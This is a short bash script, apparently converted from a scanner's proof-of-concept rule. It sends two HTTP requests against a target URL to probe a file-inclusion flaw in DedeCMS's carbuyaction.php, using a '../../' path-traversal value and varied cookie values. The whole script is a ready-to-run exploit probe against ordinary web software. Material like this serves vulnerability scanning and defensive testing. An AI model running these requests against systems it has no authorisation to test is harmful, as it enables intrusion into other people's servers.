#!/bin/bash
# Converted from pocs\dedecms-carbuyaction-fileinclude.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/plus/carbuyaction.php?dopost=return&code=../../" "Cookie:code=alipay"

echo "Using ./bin/httpie.exe to run rule r1..."
./bin/httpie.exe GET "$1/plus/carbuyaction.php?dopost=return&code=../../" "Cookie:code=cod"
